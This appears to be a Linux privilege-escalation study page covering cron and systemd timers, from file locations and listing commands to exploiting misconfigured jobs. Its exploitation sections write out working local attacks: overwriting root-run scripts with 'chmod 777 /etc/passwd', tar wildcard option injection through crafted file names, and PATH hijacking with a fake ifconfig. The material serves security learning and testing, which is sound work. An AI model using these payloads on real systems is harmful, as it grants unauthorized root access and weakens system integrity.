# Cron Jobs & Systemd Timers in Linux

Cron jobs and systemd timers are both mechanisms for scheduling and automating tasks in Linux, but they operate through different subsystems. This guide explains how cron jobs work, where to locate them, and how to analyze or exploit potential misconfigurations.

- Cron is a classic job scheduler that executes commands or scripts periodically based on time expressions.

- Each cron job follows the format:

```bash
vim /etc/crontab
```

```text
# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name  command to be executed
```

## Key Cron File Locations

| Path               | Description                                     |
|--------------------|------------------------------------------------|
| `/etc/crontab`     | Main system-wide cron configuration file; includes user field. |
| `/etc/cron.d/`     | Directory for additional system-wide cron job definitions. |
| `/etc/cron.daily/` | Scripts executed once each day.                 |
| `/etc/cron.hourly/`| Scripts executed once each hour.                |
| `/etc/cron.weekly/`| Scripts executed once each week.                |
| `/etc/cron.monthly/`| Scripts executed once each month.               |
| `/etc/cron.allow`   | Optional file specifying users allowed to use cron. |
| `/etc/cron.deny`    | Optional file specifying users denied from using cron. |
| `/var/spool/cron/`  | Stores individual user crontabs.                |


## Listing and Viewing Cron Jobs

- List current user’s cron jobs:

```bash
crontab -l
```

- View system-wide cron jobs:

```bash
cat /etc/crontab
```

```bash
ls -la /etc/cron.*
```

- Check all user-specific cron jobs:

```bash
ls -la /var/spool/cron/
```

```bash
cat /var/spool/cron/*
```

- View cron logs (depending on system):

```bash
cat /var/log/cron
```

```bash
cat /var/log/syslog
```

## Writable Script Exploitation

- If a cron job runs a script as root, and that script is writable by a lower-privileged user, the user can modify it to perform malicious actions.

- Check for writable cron files:

```bash
find /etc/cron* /var/spool/cron* -type f -writable 2>/dev/null
```

- Example:

```bash
vim /etc/crontab
```

```bash
SHELL=/bin/bash
PATH=/sbin:/bin:/usr/sbin:/usr/bin
MAILTO=root

# For details see man 4 crontabs

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name  command to be executed
  *  *  *  *  * root /tmp/backup.sh
```

- If `/tmp/backup.sh` is writable, an attacker could inject commands like:

```bash
echo 'chmod 777 /etc/passwd' > /tmp/backup.sh
```

```bash
chmod +x /tmp/backup.sh
```


## Wildcard Expansion Exploit

- Misuse of wildcards in commands like `tar` can be exploited via option injection.

- Example vulnerable job:

```bash
vim /etc/crontab
```

```bash
SHELL=/bin/bash
PATH=/sbin:/bin:/usr/sbin:/usr/bin
MAILTO=root

# For details see man 4 crontabs

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name  command to be executed
  *  *  *  *  * root tar -czf /tmp/backup.tar.gz /home/armour/*
```

- By creating files like:

```bash
echo 'chmod 777 /etc/passwd' > backup.sh
```

```bash
chmod +x backup.sh
```

```bash
echo "" > "--checkpoint-action=exec=sh backup.sh"
```

```bash
echo "" > "--checkpoint-action=exec=sh /home/armour/backup.sh"
```

```bash
echo "" > --checkpoint=1
```

- The attacker can trigger code execution when cron runs `tar`.

## PATH Hijacking

When commands in crontab do not use absolute paths, a malicious binary in the PATH can be executed instead.

- Example crontab:

```bash
# /etc/crontab: system-wide crontab
# Unlike any other crontab you don't have to run the `crontab'
# command to install the new version when you edit this file
# and files in /etc/cron.d. These files also have username fields,
# that none of the other crontabs do.

SHELL=/bin/sh
PATH=/home/armour/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name command to be executed
*  *    * * * 	root 	ifconfig > /tmp/ip.txt
```

- Exploit:

```bash
mkdir -p /home/armour/bin
```

```bash
echo 'chmod 777 /etc/passwd' > /home/armour/bin/ifconfig
```

```bash
chmod +x /home/armour/bin/ifconfig
```


## Systemd Timers (Modern Alternative)

Systemd timers are an alternative to cron. They use unit files for scheduling, providing better reliability and logging.

- Timer unit path: `/etc/systemd/system/*.timer`
- Corresponding service: `/etc/systemd/system/*.service`

### Basic Commands:

- List timers:

```bash
systemctl list-timers
```

- View timer details:

```bash
systemctl cat mytimer.timer
```

- Enable & start a timer:

```bash
systemctl enable mytimer.timer
```

```bash
systemctl start mytimer.timer
```

### Timer example:

- Timer intervals are specified in unit files, such as:

```ini
[Timer]
OnCalendar=*-*-* *:00:00
Persistent=true
```


## Verification Commands Summary

- Check all cron directories

```bash
ls -lh /etc/cron*
```

```bash
cat /etc/crontab
```

```bash
ls -alh /var/spool/cron
```

### Manage crontabs

- Edit current user’s cron jobs

```bash
crontab -e
```

- List jobs

```bash
crontab -l
```

- Remove all jobs

```bash
crontab -r
```

- Logs and debugging

```bash
cat /var/log/cron
```

```bash
cat /var/log/syslog
```

```bash
journalctl -u cron
```

## Related
- [Linux Privilege Escalation](../README.md) — parent hub
- [Cron (Path)](Cron-(Path).md) — PATH abuse in cron jobs
- [Cron (Wildcards)](Cron-(Wildcards).md) — wildcard injection in cron jobs
- [Cron (File Overwrite)](Cron-(File-Overwrite).md) — overwriting root-run scripts
- [Systemd and Systemd Timers](Systemd-and-Systemd-Timers.md) — systemd timer escalation
